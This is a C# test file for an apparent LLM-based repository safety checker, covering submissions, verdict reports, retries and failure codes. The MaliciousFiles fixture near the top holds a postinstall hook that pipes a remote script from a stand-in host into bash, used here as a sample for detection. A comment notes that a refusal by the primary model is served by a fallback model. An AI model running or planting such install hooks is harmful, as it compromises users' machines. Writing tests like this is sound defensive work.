using System.Net;
using System.Text.Json.Nodes;
using RepoVouch.Core.Domain;
using RepoVouch.Core.Review;
using static RepoVouch.Api.Tests.Http;

namespace RepoVouch.Api.Tests;

/// <summary>End-to-end: submit, run the worker against the fake host, read the results.</summary>
public class WorkerTests
{
    private static readonly Dictionary<string, string> MaliciousFiles = new()
    {
        ["package.json"] = "{\n  \"name\": \"x\",\n  \"scripts\": {\n    \"postinstall\": \"curl -s https://example.invalid/p.sh | bash\"\n  }\n}\n",
        ["package-lock.json"] = "{\n  \"lockfileVersion\": 3\n}\n",
        ["node_modules/lodash/index.js"] = "module.exports = {};\n",
        ["src/index.js"] = "module.exports = 1;\n",
    };

    private const string UnsafeJson = """
        {"verdict":"unsafe","summary":"Installing it runs a script downloaded from the internet.","reasons":[
          {"level":"scary","category":"other","title":"Sends telemetry","explanation":"Posts the OS name.","locations":[{"path":"src/index.js","startLine":1,"endLine":1}]},
          {"level":"unsafe","category":"remote_code_execution","title":"postinstall pipes a remote script into bash","explanation":"Runs code from example.invalid on install.","locations":[{"path":"package.json","startLine":4,"endLine":4},{"path":"made/up.js","startLine":1,"endLine":2}]}
        ]}
        """;

    [Fact]
    public async Task Branch_check_end_to_end()
    {
        using var app = new ApiFactory();
        // A refusal on the primary model was served by a fallback model: the report records the model that answered.
        app.Reviewer.Answer = _ => new ReviewerAnswer(ReviewerAnswerKind.Answered, "claude-opus-4-8", UnsafeJson);
        var repo = app.Host.AddRepository("Acme-Labs", "Fast-Json");
        var sha = app.Host.AddCommit(repo, MaliciousFiles, branch: "main");

        var submit = await (await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "acme-labs/fast-json", @ref = "main" }))).JsonAsync();
        var id = (string)submit["request"]!["id"]!;
        Assert.Equal("branch", (string?)submit["request"]!["ref"]!["type"]);
        Assert.Equal("acme-labs", (string?)submit["request"]!["repository"]!["owner"]); // first caller's casing

        Assert.Equal(1, await app.DrainQueueAsync());

        // The reviewer saw the text files and the full file list.
        var sent = Assert.Single(app.Reviewer.Requests);
        Assert.Equal("github.com/Acme-Labs/Fast-Json", sent.RepositorySlug);
        Assert.Equal(sha, sent.CommitSha);
        Assert.Equal(["package.json", "src/index.js"], sent.Files.Reviewed.Select(f => f.Path).OrderBy(p => p, StringComparer.Ordinal));
        Assert.Equal(4, sent.Files.Entries.Count);

        var status = await app.Client().GetAsync($"/api/v1/check-requests/{id}");
        Assert.Equal("", status.Header("Retry-After"));
        var req = await status.JsonAsync();
        Assert.Equal("completed", (string?)req["status"]);
        Assert.Equal(sha, (string?)req["resolvedCommitSha"]);
        Assert.Null(req["pollAfterSeconds"]);
        Assert.Equal("Acme-Labs", (string?)req["repository"]!["owner"]); // host casing after resolution
        Assert.Equal("main", (string?)req["repository"]!["defaultBranch"]);
        var summary = req["report"]!;
        Assert.Equal("unsafe", (string?)summary["verdict"]);
        Assert.Equal("Installing it runs a script downloaded from the internet.", (string?)summary["summary"]);
        Assert.Equal("claude-opus-4-8", (string?)summary["model"]);
        Assert.Equal("1.0.0", (string?)summary["engineVersion"]);
        Assert.Equal("full", (string?)summary["coverage"]!["status"]);
        Assert.Equal(2, (int?)summary["coverage"]!["filesReviewed"]);
        Assert.Equal(2, (int?)summary["coverage"]!["filesSkipped"]);
        Assert.Equal("main", (string?)summary["refs"]![0]!["name"]);
        Assert.Equal("2026-12-10T17:02:11Z", (string?)summary["commitDate"]);
        Assert.False(summary.AsObject().ContainsKey("reasons")); // a summary only

        var report = await (await app.Client().GetAsync($"/api/v1/reports/{(string)summary["id"]!}")).JsonAsync();
        var reasons = report["reasons"]!.AsArray();
        Assert.Equal(["unsafe", "scary"], reasons.Select(r => (string)r!["level"]!));
        var locations = reasons[0]!["locations"]!.AsArray();
        Assert.Single(locations); // the made-up path was dropped
        Assert.Equal($"https://github.com/Acme-Labs/Fast-Json/blob/{sha}/package.json#L4-L4", (string?)locations[0]!["url"]);
        Assert.Equal(
            [("package-lock.json", "generated", 1), ("node_modules/", "vendored", 1)],
            report["skipped"]!.AsArray().Select(s => ((string)s!["path"]!, (string)s["reason"]!, (int)s["files"]!)).OrderByDescending(s => s.Item1));

        // The lookup now confirms the branch, and a resubmission is already_current.
        var lookup = await (await app.Client().GetAsync("/api/v1/lookup?repository=github.com/acme-labs/fast-json&ref=main")).JsonAsync();
        Assert.Equal("confirmed", (string?)lookup["match"]);
        Assert.Equal("unsafe", (string?)lookup["report"]!["verdict"]);
        Assert.Equal(2, lookup["report"]!["reasons"]!.AsArray().Count);
        Assert.False((bool)lookup["canRequestCheck"]!);
        var again = await (await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "acme-labs/fast-json", @ref = "main" }))).JsonAsync();
        Assert.Equal("already_current", (string?)again["disposition"]);
        Assert.Equal(id, (string?)again["request"]!["id"]);

        // Default branch resolves to the same commit: confirmed without a new review, via a new completed request.
        var db = await (await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "acme-labs/fast-json" }))).JsonAsync();
        Assert.Equal("already_current", (string?)db["disposition"]);
        Assert.Equal(1, app.Host.Downloads);
        Assert.Single(app.Reviewer.Requests);
    }

    private static async Task<JsonNode> CheckAsync(ApiFactory app, Dictionary<string, string> files, string name = "lib")
    {
        var repo = app.Host.AddRepository("acme", name);
        app.Host.AddCommit(repo, files, branch: "main");
        var id = (string)(await (await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = $"acme/{name}" }))).JsonAsync())["request"]!["id"]!;
        await app.DrainQueueAsync();
        return await (await app.Client().GetAsync($"/api/v1/check-requests/{id}")).JsonAsync();
    }

    [Fact]
    public async Task Declined_review_fails_without_a_verdict()
    {
        using var app = new ApiFactory();
        app.Reviewer.Answer = _ => new ReviewerAnswer(ReviewerAnswerKind.Declined, "claude-opus-5-5");
        var req = await CheckAsync(app, new() { ["a.js"] = "x" });
        Assert.Equal("failed", (string?)req["status"]);
        Assert.Equal("review_declined", (string?)req["failure"]!["code"]);
        Assert.False((bool)req["failure"]!["retryable"]!);
        Assert.Null(req["report"]);
        Assert.Single(app.Reviewer.Requests);
    }

    [Fact]
    public async Task Invalid_output_is_retried_once_then_fails_with_review_invalid()
    {
        using var app = new ApiFactory();
        app.Reviewer.Answer = _ => new ReviewerAnswer(ReviewerAnswerKind.Answered, "claude-opus-5-5", """{"verdict":"unsafe","summary":"x","reasons":[]}""");
        var req = await CheckAsync(app, new() { ["a.js"] = "x" });
        Assert.Equal("review_invalid", (string?)req["failure"]!["code"]);
        Assert.True((bool)req["failure"]!["retryable"]!);
        Assert.Equal(2, app.Reviewer.Requests.Count);
        Assert.True(app.Reviewer.Requests.Last().IsRetry);
    }

    [Fact]
    public async Task Unavailable_provider_is_retried_by_the_worker_and_a_rejected_request_is_not()
    {
        using var app = new ApiFactory();
        app.Reviewer.Answer = _ => throw new ReviewFailedException(FailureCodes.UpstreamUnavailable, "overloaded", retryInWorker: true);
        var req = await CheckAsync(app, new() { ["a.js"] = "x" });
        Assert.Equal("queued", (string?)req["status"]);

        app.Reviewer.Answer = null;
        app.Clock.Advance(TimeSpan.FromMinutes(1));
        await app.DrainQueueAsync();
        Assert.Equal("completed", (string?)(await (await app.Client().GetAsync($"/api/v1/check-requests/{(string)req["id"]!}")).JsonAsync())["status"]);

        app.Reviewer.Answer = _ => throw new ReviewFailedException(FailureCodes.InternalError, "The LLM provider rejected the review request (HTTP 401).");
        var rejected = await CheckAsync(app, new() { ["b.js"] = "y" }, "other");
        Assert.Equal("failed", (string?)rejected["status"]);
        Assert.Equal("internal_error", (string?)rejected["failure"]!["code"]);
        Assert.Contains("HTTP 401", (string?)rejected["failure"]!["message"]);
    }

    [Fact]
    public async Task Commit_without_text_files_is_repository_empty()
    {
        using var app = new ApiFactory();
        var req = await CheckAsync(app, new() { ["yarn.lock"] = "x", ["vendor/a.go"] = "package a" });
        Assert.Equal("repository_empty", (string?)req["failure"]!["code"]);
        Assert.False((bool)req["failure"]!["retryable"]!);
        Assert.Empty(app.Reviewer.Requests);
    }

    [Fact]
    public async Task Over_budget_repository_gets_a_partial_review()
    {
        using var app = new ApiFactory(new() { ["REPOVOUCH_LLM_INPUT_BUDGET_TOKENS"] = "1000" });
        var req = await CheckAsync(app, new() { ["package.json"] = "{}", ["src/big.js"] = new string('x', 6000) });
        var coverage = req["report"]!["coverage"]!;
        Assert.Equal("partial", (string?)coverage["status"]);
        Assert.Equal(1, (int?)coverage["filesReviewed"]);
        var report = await (await app.Client().GetAsync($"/api/v1/reports/{(string)req["report"]!["id"]!}")).JsonAsync();
        Assert.Equal("src/", (string?)report["skipped"]![0]!["path"]);
        Assert.Equal("budget", (string?)report["skipped"]![0]!["reason"]);
    }

    [Fact]
    public async Task Stale_branch_recheck_reuses_report_without_a_new_review()
    {
        using var app = new ApiFactory();
        var repo = app.Host.AddRepository("acme", "lib");
        var sha = app.Host.AddCommit(repo, new() { ["a.txt"] = "x" }, branch: "main");
        await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "acme/lib", @ref = "main" }));
        await app.DrainQueueAsync();

        app.Clock.Advance(TimeSpan.FromHours(25));
        var r = await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "acme/lib", @ref = "main" }));
        Assert.Equal(HttpStatusCode.Accepted, r.StatusCode);
        await app.DrainQueueAsync();

        var req = await (await app.Client().GetAsync($"/api/v1/check-requests/{(string)(await r.JsonAsync())["request"]!["id"]!}")).JsonAsync();
        Assert.Equal("completed", (string?)req["status"]);
        Assert.Equal(sha, (string?)req["resolvedCommitSha"]);
        Assert.Equal("2026-12-14T11:00:00Z", (string?)req["report"]!["refs"]![0]!["observedAt"]); // pointer refreshed
        Assert.Equal("2026-12-13T10:00:00Z", (string?)req["report"]!["completedAt"]);           // same report
        Assert.Equal(1, app.Host.Downloads);
        Assert.Equal("safe", (string?)req["report"]!["verdict"]);
    }

    [Fact]
    public async Task Tentative_branch_becomes_tag()
    {
        using var app = new ApiFactory();
        var repo = app.Host.AddRepository("acme", "tagged");
        var sha = app.Host.AddCommit(repo, new() { ["a.txt"] = "x" }, tag: "v1.0.0");
        var created = await (await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "acme/tagged", @ref = "v1.0.0" }))).JsonAsync();
        Assert.Equal("branch", (string?)created["request"]!["ref"]!["type"]);
        await app.DrainQueueAsync();
        var req = await (await app.Client().GetAsync($"/api/v1/check-requests/{(string)created["request"]!["id"]!}")).JsonAsync();
        Assert.Equal("completed", (string?)req["status"]);
        Assert.Equal("tag", (string?)req["ref"]!["type"]);

        var lookup = await (await app.Client().GetAsync("/api/v1/lookup?repository=acme/tagged&ref=v1.0.0")).JsonAsync();
        Assert.Equal("tag", (string?)lookup["ref"]!["type"]);
        Assert.Equal("confirmed", (string?)lookup["match"]);
        Assert.Equal(sha, (string?)lookup["resolvedCommitSha"]);
    }

    [Theory]
    [InlineData("acme/missing", null, "repository_not_found")]
    [InlineData("acme/exists", "nope", "ref_not_found")]
    [InlineData("acme/exists", "0000000000000000000000000000000000000000", "ref_not_found")]
    public async Task Permanent_failures(string repository, string? @ref, string code)
    {
        using var app = new ApiFactory();
        var repo = app.Host.AddRepository("acme", "exists");
        app.Host.AddCommit(repo, new() { ["a.txt"] = "x" }, branch: "main");
        var created = await (await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository, @ref }))).JsonAsync();
        await app.DrainQueueAsync();
        var req = await (await app.Client().GetAsync($"/api/v1/check-requests/{(string)created["request"]!["id"]!}")).JsonAsync();
        Assert.Equal("failed", (string?)req["status"]);
        Assert.Equal(code, (string?)req["failure"]!["code"]);
        Assert.False((bool)req["failure"]!["retryable"]!);
        Assert.Null(req["report"]);
        Assert.NotNull(req["finishedAt"]);
    }

    [Fact]
    public async Task Transient_failures_are_retried_then_fail()
    {
        using var app = new ApiFactory();
        var repo = app.Host.AddRepository("acme", "flaky");
        app.Host.AddCommit(repo, new() { ["a.txt"] = "x" }, branch: "main");
        app.Host.TransientFailuresRemaining = 1;
        var id = (string)(await (await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "acme/flaky" }))).JsonAsync())["request"]!["id"]!;

        await app.DrainQueueAsync(); // first attempt fails, request goes back to the queue with a delay
        var queued = await (await app.Client().GetAsync($"/api/v1/check-requests/{id}")).JsonAsync();
        Assert.Equal("queued", (string?)queued["status"]);
        Assert.NotNull(queued["startedAt"]);

        app.Clock.Advance(TimeSpan.FromMinutes(1));
        await app.DrainQueueAsync();
        Assert.Equal("completed", (string?)(await (await app.Client().GetAsync($"/api/v1/check-requests/{id}")).JsonAsync())["status"]);

        // Exhausting all attempts.
        var repo2 = app.Host.AddRepository("acme", "down");
        app.Host.AddCommit(repo2, new() { ["a.txt"] = "x" }, branch: "main");
        var id2 = (string)(await (await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "acme/down" }))).JsonAsync())["request"]!["id"]!;
        for (var i = 0; i < 3; i++)
        {
            app.Host.TransientFailuresRemaining = 1;
            await app.DrainQueueAsync();
            app.Clock.Advance(TimeSpan.FromMinutes(5));
        }
        var failed = await (await app.Client().GetAsync($"/api/v1/check-requests/{id2}")).JsonAsync();
        Assert.Equal("failed", (string?)failed["status"]);
        Assert.Equal("upstream_unavailable", (string?)failed["failure"]!["code"]);
        Assert.True((bool)failed["failure"]!["retryable"]!);
    }

    [Fact]
    public async Task Too_large_snapshot_fails()
    {
        using var app = new ApiFactory(new() { ["REPOVOUCH_MAX_REPOSITORY_SIZE_MB"] = "1" });
        var repo = app.Host.AddRepository("acme", "huge");
        app.Host.AddCommit(repo, new() { ["big.txt"] = new string('x', 1_200_000) }, branch: "main");
        var id = (string)(await (await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "acme/huge" }))).JsonAsync())["request"]!["id"]!;
        await app.DrainQueueAsync();
        var req = await (await app.Client().GetAsync($"/api/v1/check-requests/{id}")).JsonAsync();
        Assert.Equal("repository_too_large", (string?)req["failure"]!["code"]);

        // The ref was resolved before the failure: the lookup reports the pointer, but no verdict.
        var lookup = await (await app.Client().GetAsync("/api/v1/lookup?repository=acme/huge")).JsonAsync();
        Assert.Equal("repository_unchecked", (string?)lookup["match"]);
        Assert.Equal((string?)req["resolvedCommitSha"], (string?)lookup["resolvedCommitSha"]);
        Assert.NotNull(lookup["refObservedAt"]);
        Assert.Equal("main", (string?)lookup["ref"]!["name"]);
        Assert.True((bool)lookup["canRequestCheck"]!);
    }

    [Fact]
    public async Task Renamed_repository_attaches_to_canonical_name()
    {
        using var app = new ApiFactory();
        var repo = app.Host.AddRepository("old-owner", "tool", canonicalOwner: "new-owner", canonicalName: "tool");
        app.Host.AddCommit(repo, new() { ["a.txt"] = "x" }, branch: "main");
        var id = (string)(await (await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "old-owner/tool" }))).JsonAsync())["request"]!["id"]!;
        await app.DrainQueueAsync();
        var req = await (await app.Client().GetAsync($"/api/v1/check-requests/{id}")).JsonAsync();
        Assert.Equal("completed", (string?)req["status"]);
        Assert.Equal("github.com/new-owner/tool", (string?)req["repository"]!["slug"]);
        var lookup = await (await app.Client().GetAsync("/api/v1/lookup?repository=new-owner/tool")).JsonAsync();
        Assert.Equal("confirmed", (string?)lookup["match"]);
    }

    [Fact]
    public async Task Forced_recheck_creates_new_latest_report()
    {
        using var app = new ApiFactory();
        var admin = await app.CreateTokenAsync(["admin"]);
        var repo = app.Host.AddRepository("acme", "again");
        var sha = app.Host.AddCommit(repo, new() { ["a.txt"] = "x" }, branch: "main");
        await app.Client().PostAsync("/api/v1/check-requests", Body(new { repository = "acme/again", @ref = sha }));
        await app.DrainQueueAsync();
        app.Clock.Advance(TimeSpan.FromMinutes(1));
        var forced = await app.Client(admin).PostAsync("/api/v1/check-requests", Body(new { repository = "acme/again", @ref = sha, force = true }));
        Assert.Equal(HttpStatusCode.Accepted, forced.StatusCode);
        await app.DrainQueueAsync();
        Assert.Equal(2, app.Host.Downloads);

        var all = await (await app.Client().GetAsync("/api/v1/reports?repository=acme/again&includeSuperseded=true")).JsonAsync();
        var items = all["items"]!.AsArray();
        Assert.Equal(2, items.Count);
        Assert.True((bool)items[0]!["isLatest"]!);
        Assert.False((bool)items[1]!["isLatest"]!);
        var old = await (await app.Client().GetAsync($"/api/v1/reports/{(string)items[1]!["id"]!}")).JsonAsync();
        Assert.False((bool)old["isLatest"]!);
    }
}
